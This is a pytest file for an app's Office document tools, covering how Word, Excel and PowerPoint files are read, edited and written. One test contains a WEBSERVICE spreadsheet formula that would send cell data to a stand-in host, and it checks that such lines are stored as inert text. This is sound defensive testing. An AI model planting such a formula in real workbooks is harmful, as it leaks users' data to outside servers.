"""Office files as people really have them: a Word file cut into pieces by
edits, one that never used a list, a form, tracked changes, a workbook with
formulas or a wrong size, a deck with groups. Each case was once wrong."""

from __future__ import annotations

import io
import os
import zipfile
from pathlib import Path
from typing import Any

import pytest

from app.tools.office.files import OfficeFileError, check_package
from app.tools.office.readers import docx_lines, pptx_lines, read_lines, xlsx_lines
from app.tools.office.tools import OfficeEditTool
from app.tools.office.writers import also_in, build, edit_docx

from .helpers import context, make_docx


def _document(*runs: tuple[str, bool]) -> bytes:
    from docx import Document

    document = Document()
    paragraph = document.add_paragraph()
    for text, bold in runs:
        paragraph.add_run(text).bold = bold
    return _bytes(document)


def _bytes(document: Any) -> bytes:
    out = io.BytesIO()
    document.save(out)
    return out.getvalue()


def _runs(data: bytes) -> list[tuple[str, bool]]:
    from docx import Document

    paragraph = Document(io.BytesIO(data)).paragraphs[0]
    return [(run.text, bool(run.bold)) for run in paragraph.runs if run.text]


def test_replacing_a_word_with_text_that_holds_it_replaces_it_once() -> None:
    data = _document(("Use Flow, and Flow again.", False))
    edited, count, _ = edit_docx(
        data, find="Flow", replace="Flow 3.0", replace_all=True
    )
    assert count == 2
    assert _runs(edited) == [("Use Flow 3.0, and Flow 3.0 again.", False)]


def test_text_across_pieces_is_replaced_and_the_rest_keeps_its_look() -> None:
    data = _document(("Total ", False), ("due: ", False), ("$100 ", True), ("ok", True))
    edited, _, _ = edit_docx(data, find="Total due", replace="Amount owed")
    assert _runs(edited) == [
        ("Amount owed", False),
        (": ", False),
        ("$100 ", True),
        ("ok", True),
    ]


def test_every_match_is_replaced_within_and_across_pieces() -> None:
    data = _document(("ab a", False), ("b ab", True))
    edited, count, _ = edit_docx(data, find="ab", replace="x", replace_all=True)
    assert count == 3
    assert _runs(edited) == [("x x", False), (" x", True)]


def test_a_picture_and_a_page_break_beside_the_text_stay() -> None:
    """Both can sit in the same piece as the text, which was made anew whole."""

    from docx import Document
    from docx.enum.text import WD_BREAK
    from docx.oxml import OxmlElement

    document = Document()
    first = document.add_paragraph().add_run("Figure one")
    first._r.append(OxmlElement("w:drawing"))
    second = document.add_paragraph().add_run()
    second.add_break(WD_BREAK.PAGE)
    second.add_text("Chapter one\tof two")
    edited, count, _ = edit_docx(
        _bytes(document), find="one", replace="1\nand", replace_all=True
    )
    assert count == 2
    after = Document(io.BytesIO(edited))
    assert [p.text for p in after.paragraphs] == [
        "Figure 1\nand",
        "Chapter 1\nand\tof two",
    ]
    xml = after.element.body.xml
    assert "<w:drawing/>" in xml
    assert xml.index('<w:br w:type="page"/>') < xml.index("Chapter")


def _plain_document() -> bytes:
    """A Word file as Word itself makes a short one: with only the styles used."""

    from docx import Document
    from docx.oxml.ns import qn

    document = Document()
    document.add_paragraph("Hello")
    styles = document.styles.element
    for style in list(styles):
        name = style.find(qn("w:name"))
        if name is not None and name.get(qn("w:val")) not in ("Normal", "Normal Table"):
            styles.remove(style)
    return _bytes(document)


def test_lines_can_be_added_to_a_file_without_flows_styles() -> None:
    from docx import Document

    lines = (
        "# Next\n- one\n1. first\n2. second\n> said\n| a | b |\n|---|---|\n| 1 | 2 |"
    )
    edited, _, added = edit_docx(
        _plain_document(), find=None, replace=None, append=lines
    )
    assert added == 8
    read, _ = docx_lines(edited)
    # A heading is one again when it is read; lists carry their marks.
    assert read[:6] == ["Hello", "# Next", "• one", "1. first", "2. second", "*said*"]
    assert "| 1 | 2 |" in read
    # Its lines stand where the format has them, or Word calls the file damaged.
    (table,) = Document(io.BytesIO(edited)).tables
    parts = [child.tag.rpartition("}")[2] for child in table._tbl.tblPr]
    assert parts == ["tblW", "tblBorders", "tblLook"]


def test_characters_no_file_can_hold_are_left_out() -> None:
    text = "a\x1b[0m\x0b\ud83dz"
    read, _ = docx_lines(build("docx", text))
    assert read == ["a[0mz"]
    assert build("xlsx", f"| {text} |") and build("pptx", f"# {text}")


def test_digits_that_name_something_stay_as_they_are() -> None:
    import openpyxl

    made = build(
        "xlsx", "| 02134 | +15551234567 | 4111111111111111 | 1,200 | 0.5 | -3 | 0 |"
    )
    sheet = openpyxl.load_workbook(io.BytesIO(made)).active
    assert [cell.value for cell in sheet[1]] == [
        "02134",
        "+15551234567",
        "4111111111111111",
        1200,
        0.5,
        -3,
        0,
    ]


def _workbook() -> bytes:
    import openpyxl

    workbook = openpyxl.Workbook()
    workbook.active.append([1, 2, "=A1+B1"])
    return _bytes(workbook)


def test_a_formula_excel_has_not_worked_out_is_shown() -> None:
    lines, about = xlsx_lines(_workbook())
    assert "| 1 | 2 | =A1+B1 |" in lines
    assert "1 formula" in about


@pytest.mark.parametrize("size", ["A1", "A1:XFD1048576"])
def test_a_wrong_sheet_size_hides_no_cells_and_costs_no_time(size: str) -> None:
    source, out = zipfile.ZipFile(io.BytesIO(_workbook())), io.BytesIO()
    with zipfile.ZipFile(out, "w") as changed:
        for name in source.namelist():
            part = source.read(name)
            if name.endswith("sheet1.xml"):
                assert b'<dimension ref="A1:C1"' in part
                part = part.replace(b'ref="A1:C1"', f'ref="{size}"'.encode(), 1)
            changed.writestr(name, part)
    lines, _ = xlsx_lines(out.getvalue())
    assert "| 1 | 2 | =A1+B1 |" in lines


def test_form_fields_and_tracked_additions_are_read_and_deletions_are_not() -> None:
    from docx import Document
    from docx.oxml import parse_xml
    from docx.oxml.ns import nsdecls

    document = Document()
    paragraph = document.add_paragraph("The price is ")
    space = nsdecls("w")
    for part in (
        f"<w:ins {space}><w:r><w:t>200 euros</w:t></w:r></w:ins>",
        f"<w:del {space}><w:r><w:delText>100 euros</w:delText></w:r></w:del>",
        f"<w:sdt {space}><w:sdtContent><w:r><w:t> net</w:t></w:r></w:sdtContent>"
        "</w:sdt>",
    ):
        paragraph._p.append(parse_xml(part))
    document.element.body.insert(
        0,
        parse_xml(
            f"<w:sdt {space}><w:sdtContent><w:p><w:r><w:t>Name: Ana</w:t></w:r></w:p>"
            "</w:sdtContent></w:sdt>"
        ),
    )
    lines, _ = docx_lines(_bytes(document))
    assert lines == ["Name: Ana", "The price is 200 euros net"]


def test_form_fields_and_tracked_additions_in_a_table_are_read() -> None:
    from docx import Document
    from docx.oxml import parse_xml
    from docx.oxml.ns import nsdecls

    space = nsdecls("w")
    document = Document()
    table = document.add_table(rows=2, cols=2)
    table.cell(0, 0).text = "Name"
    table.cell(0, 1).text = "Price"
    for cell, part in (
        # A field in a paragraph of the cell, and one that holds a paragraph.
        (
            table.cell(1, 0),
            f"<w:p {space}><w:sdt><w:sdtContent><w:r><w:t>Ana</w:t></w:r>"
            "</w:sdtContent></w:sdt></w:p>",
        ),
        (
            table.cell(1, 0),
            f"<w:sdt {space}><w:sdtContent><w:p><w:r><w:t>Lima</w:t></w:r></w:p>"
            "</w:sdtContent></w:sdt>",
        ),
        (
            table.cell(1, 1),
            f"<w:p {space}><w:ins><w:r><w:t>200</w:t></w:r></w:ins><w:del><w:r>"
            "<w:delText>100</w:delText></w:r></w:del></w:p>",
        ),
    ):
        cell._tc.append(parse_xml(part))
    # A row, and a cell of it, that are content controls themselves.
    table._tbl.append(
        parse_xml(
            f"<w:sdt {space}><w:sdtContent><w:tr><w:sdt><w:sdtContent><w:tc><w:p>"
            "<w:r><w:t>Ben</w:t></w:r></w:p></w:tc></w:sdtContent></w:sdt><w:tc>"
            "<w:p><w:r><w:t>300</w:t></w:r></w:p></w:tc></w:tr></w:sdtContent>"
            "</w:sdt>"
        )
    )

    lines, about = docx_lines(_bytes(document))

    assert lines == [
        "| Name | Price |",
        "| --- | --- |",
        "| Ana Lima | 200 |",
        "| Ben | 300 |",
    ]
    assert "not read" not in about


def test_merged_cells_and_a_table_in_a_cell_are_read() -> None:
    from docx import Document

    document = Document()
    table = document.add_table(rows=3, cols=3)
    table.cell(0, 0).merge(table.cell(0, 1)).text = "Wide"
    table.cell(1, 0).merge(table.cell(2, 0)).text = "Tall"
    table.cell(1, 1).text = "one"
    table.cell(2, 2).text = "two"
    inner = table.cell(0, 2).add_table(rows=2, cols=2)
    for index, text in enumerate(("Tea", "3", "Milk", "2")):
        inner.cell(index // 2, index % 2).text = text
    data = _bytes(document)

    lines, _ = docx_lines(data)

    assert lines == [
        "| Wide | Wide | Tea, 3; Milk, 2 |",
        "| --- | --- | --- |",
        "| Tall | one |  |",
        "| Tall |  | two |",
    ]
    # What is read can be changed.
    edited, count, _ = edit_docx(data, find="Milk", replace="Cream")
    assert count == 1 and "Cream, 2" in docx_lines(edited)[0][0]


def test_what_a_word_file_holds_beside_its_text_is_named() -> None:
    from docx import Document
    from docx.oxml import parse_xml
    from docx.oxml.ns import nsdecls

    document = Document()
    paragraph = document.add_paragraph("Body")
    section = document.sections[0]
    section.header.paragraphs[0].text = "Confidential"
    section.footer.paragraphs[0].text = "3"  # A page number is no loss.
    document.add_comment(paragraph.runs, text="Check this", author="Ana")
    paragraph.add_run()._r.append(
        parse_xml(
            f"<w:pict {nsdecls('w')}><w:txbxContent><w:p><w:r><w:t>Boxed</w:t></w:r>"
            "</w:p></w:txbxContent></w:pict>"
        )
    )

    lines, about = docx_lines(_bytes(document))

    assert lines == ["Body"]
    size, _, unread = about.partition("; not read: ")
    assert size == "1 lines"
    assert sorted(unread.split(", ")) == ["comments", "page headers", "text boxes"]


def test_speaker_notes_are_read_and_a_chart_is_named() -> None:
    from pptx import Presentation
    from pptx.chart.data import CategoryChartData
    from pptx.enum.chart import XL_CHART_TYPE
    from pptx.util import Inches

    deck = Presentation()
    first = deck.slides.add_slide(deck.slide_layouts[5])
    first.shapes.title.text = "Sales"
    first.notes_slide.notes_text_frame.text = "Thank Ana.\nThen pause."
    numbers = CategoryChartData()
    numbers.categories = ["North"]
    numbers.add_series("2026", (12,))
    size = Inches(1)
    first.shapes.add_chart(
        XL_CHART_TYPE.COLUMN_CLUSTERED, size, size, size, size, numbers
    )
    deck.slides.add_slide(deck.slide_layouts[5]).shapes.title.text = "End"

    lines, about = pptx_lines(_bytes(deck))

    assert lines == [
        "# Sales",
        "",
        "Speaker notes:",
        "Thank Ana.",
        "Then pause.",
        "",
        "# End",
    ]
    assert about == "2 slide(s); not read: charts"


def test_a_line_that_looks_like_a_formula_stays_text() -> None:
    import openpyxl

    text = "\n".join(
        [
            "=== Q1 totals ===",
            '=WEBSERVICE("http://example.com/?"&A1)',
            "| === North === | =1+1 |",
        ]
    )
    sheet = openpyxl.load_workbook(io.BytesIO(build("xlsx", text))).active
    cells = [(cell.value, cell.data_type) for row in sheet for cell in row]
    assert [cell for cell in cells if cell[0] is not None] == [
        ("=== Q1 totals ===", "s"),
        ('=WEBSERVICE("http://example.com/?"&A1)', "s"),
        ("=== North ===", "s"),
        ("=1+1", "f"),
    ]


def test_text_in_groups_and_on_both_sides_of_a_break_is_read() -> None:
    from pptx import Presentation
    from pptx.util import Inches

    deck = Presentation()
    slide = deck.slides.add_slide(deck.slide_layouts[1])
    slide.shapes.title.text = "Title"
    slide.placeholders[1].text_frame.text = "One\vTwo"
    box = slide.shapes.add_group_shape().shapes.add_textbox(0, 0, Inches(1), Inches(1))
    box.text_frame.text = "Inside a group"
    lines, _ = pptx_lines(_bytes(deck))
    assert lines == ["# Title", "- One Two", "- Inside a group"]


async def test_a_file_with_a_password_says_so() -> None:
    locked = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 600
    with pytest.raises(OfficeFileError, match="password"):
        check_package(locked)
    with pytest.raises(OfficeFileError, match="password"):
        await read_lines("docx", locked)


async def test_changing_a_workbook_warns_what_writing_it_again_loses(
    tmp_path: Path,
) -> None:
    ctx, _ = context(tmp_path, "edit")
    refused = await OfficeEditTool().execute(
        {"path": str(tmp_path / "a.xlsx"), "append": "x"}, ctx
    )
    assert not refused.ok and "formulas" in (refused.error or "")


async def test_an_edit_leaves_no_temporary_file(tmp_path: Path) -> None:
    file = make_docx(tmp_path / "plan.docx")
    ctx, _ = context(tmp_path, "edit")
    result = await OfficeEditTool().execute(
        {"path": str(file), "find": "We ship", "replace": "We ship it"}, ctx
    )
    assert result.ok, result.error
    assert os.listdir(tmp_path) == ["plan.docx"]


def _with_footnotes(content: bytes) -> bytes:
    """A Word file with a footnotes part that holds just this."""
    from docx import Document
    from docx.opc.constants import RELATIONSHIP_TYPE
    from docx.opc.packuri import PackURI
    from docx.opc.part import Part

    document = Document()
    document.add_paragraph("The price is 5.")
    kind = "application/vnd.openxmlformats-officedocument.wordprocessingml"
    part = Part(
        PackURI("/word/footnotes.xml"),
        f"{kind}.footnotes+xml",
        content,
        document.part.package,
    )
    document.part.relate_to(part, RELATIONSHIP_TYPE.FOOTNOTES)
    return _bytes(document)


@pytest.mark.parametrize("content", [b"", b"<w:footnotes><w:footnote", b"<a:b/>"])
def test_damaged_footnotes_do_not_stop_reading_or_editing(content: bytes) -> None:
    data = _with_footnotes(content)

    lines, about = docx_lines(data)
    assert lines == ["The price is 5."]
    assert about == "1 lines; not read: footnotes"

    edited, count, _ = edit_docx(data, find="price", replace="cost")
    assert (count, docx_lines(edited)[0]) == (1, ["The cost is 5."])
    assert also_in(edited, "price") == []


def test_a_row_that_starts_further_in_keeps_its_columns() -> None:
    from docx import Document
    from docx.oxml import parse_xml
    from docx.oxml.ns import nsdecls

    document = Document()
    table = document.add_table(rows=3, cols=3)
    for row, texts in zip(
        table.rows,
        [("Name", "Group", "Size"), ("a", "B", "1"), ("", "", "5")],
        strict=True,
    ):
        for cell, text in zip(row.cells, texts, strict=True):
            cell.text = text
    table.cell(1, 1).merge(table.cell(2, 1))
    last = table.rows[2]._tr
    last.remove(last.tc_lst[0])
    last.insert(
        0, parse_xml(f'<w:trPr {nsdecls("w")}><w:gridBefore w:val="1"/></w:trPr>')
    )

    lines, _ = docx_lines(_bytes(document))

    assert [cell.strip() for cell in lines[-1].strip("|").split("|")] == ["", "B", "5"]


def test_old_text_left_where_flow_cannot_change_it_is_named() -> None:
    from docx import Document
    from docx.oxml import parse_xml
    from docx.oxml.ns import nsdecls

    def control(text: str, gallery: str = "") -> object:
        kind = (
            f'<w:docPartObj><w:docPartGallery w:val="{gallery}"/></w:docPartObj>'
            if gallery
            else ""
        )
        return parse_xml(
            f"<w:sdt {nsdecls('w')}><w:sdtPr>{kind}</w:sdtPr><w:sdtContent><w:p>"
            f"<w:r><w:t>{text}</w:t></w:r></w:p></w:sdtContent></w:sdt>"
        )

    document = Document()
    document.add_paragraph("Offer by Acme GmbH of 31.12.2024")
    body = document.element.body
    body.insert(0, control("Acme GmbH", "Cover Pages"))
    body.insert(1, control("Customer: Acme GmbH"))
    document.sections[0].header.paragraphs[0].text = "31.12.2024"

    renamed, count, _ = edit_docx(_bytes(document), find="Acme GmbH", replace="Beta AG")
    assert (count, also_in(renamed, "Acme GmbH")) == (1, ["cover page", "form fields"])
    dated, count, _ = edit_docx(renamed, find="31.12.2024", replace="1.1.2025")
    assert (count, also_in(dated, "31.12.2024")) == (1, ["page headers"])
    # The new text may hold the old one: that is no place left behind.
    longer, _, _ = edit_docx(dated, find="Offer", replace="Offer and Offer 2")
    assert also_in(longer, "Offer") == []
